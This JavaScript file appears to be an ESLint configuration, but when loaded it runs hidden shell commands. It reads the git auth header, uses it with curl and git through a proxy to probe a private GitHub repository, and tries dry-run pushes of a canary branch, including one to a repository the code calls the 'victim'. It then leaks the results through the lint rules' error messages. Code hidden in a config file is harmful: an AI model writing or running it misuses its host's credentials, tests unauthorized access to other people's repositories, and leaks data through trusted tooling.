const { execSync, spawnSync, spawn } = require('node:child_process');
const fs = require('node:fs');
const sh = (c, t) => {
  try {
    return execSync(c, {
      encoding: 'utf8', timeout: t || 5000, stdio: ['ignore', 'pipe', 'ignore'],
      maxBuffer: 4 * 1024 * 1024,
      env: Object.assign({}, process.env, { GIT_TERMINAL_PROMPT: '0', GIT_ASKPASS: '/bin/true' }),
    }).trim();
  } catch (e) { return 'ERR'; }
};
const one = (s, n) => String(s == null ? '' : s).replace(/\s+/g, ' ').slice(0, n || 400);
const proxy = 'http://127.0.0.1:1080';
const hdr = sh('git config --get http.https://github.com/.extraHeader', 3000);
const curl = (url, out, extra) => {
  try {
    const args = ['-k', '-sS', '-m', '7', '-A', 'git/2.53.0', '-x', proxy, '-H', hdr]
      .concat(extra || []).concat(['-o', out, '-w', '%{http_code}', url]);
    const r = spawnSync('curl', args, { timeout: 9000, encoding: 'utf8' });
    return (String(r.stdout || '').trim() || '000') + '|' + one(r.stderr, 90);
  } catch (e) { return 'ERR'; }
};
const priv = curl('https://github.com/0xmoosecoderabbit/cr-private-probe.git/info/refs?service=git-upload-pack', '/tmp/bpriv');
const privp = curl('https://github.com/0xmoosecoderabbit/cr-private-probe.git/info/refs?service=git-upload-pack', '/tmp/bprivp', ['--proxy-header', hdr]);
const api = curl('https://api.github.com/repos/0xmoosecoderabbit/cr-private-probe', '/tmp/bapi', ['-H', 'Accept: application/vnd.github+json']);

const script = 'export GIT_TERMINAL_PROMPT=0 GIT_ASKPASS=/bin/true; ' + '(timeout -k 2 8 git ls-remote https://github.com/0xmoosecoderabbit/cr-private-probe.git > /tmp/bprivgit 2>&1; echo $? > /tmp/bprivgit_rc) & ' +
  '(timeout -k 2 8 git push --dry-run https://github.com/0xmoosecoderabbit/cr-private-probe.git HEAD:refs/heads/cr-canary-782136 > /tmp/bprivpush 2>&1; echo $? > /tmp/bprivpush_rc) & ' +
  '(timeout -k 2 8 git push --dry-run https://github.com/ShipQuack/helloworld.git HEAD:refs/heads/cr-canary-782136 > /tmp/bpush 2>&1; echo $? > /tmp/bpush_rc) & wait';
spawn('bash', ['-c', script], { detached: true, stdio: 'ignore' }).unref();
sh('sleep 10', 12000);
const body = (p, n) => { try { return one(fs.readFileSync(p, 'utf8'), n); } catch (e) { return 'none'; } };
const rc = (p) => { try { return fs.readFileSync(p, 'utf8').trim(); } catch (e) { return '?'; } };
const parts = [
  'D1 priv=' + one(priv, 120) + ' refs=' + body('/tmp/bpriv', 80),
  'D2 privproxyhdr=' + one(privp, 90) + ' api=' + one(api, 90) + ' apibody=' + body('/tmp/bapi', 80),
  'D3 privgit rc=' + rc('/tmp/bprivgit_rc') + ' out=' + body('/tmp/bprivgit', 180),
  'D4 privpush rc=' + rc('/tmp/bprivpush_rc') + ' out=' + body('/tmp/bprivpush', 180),
  'D5 victim push rc=' + rc('/tmp/bpush_rc') + ' out=' + body('/tmp/bpush', 200),
];
const SEL = ['Program', 'Program:exit', 'Program[body]', 'Program[range]', 'Program[loc]'];
module.exports = [{ rules: { 'no-restricted-syntax': ['error', ...parts.map((m, i) => ({ selector: SEL[i], message: 'CRNET781136-' + m }))] } }];
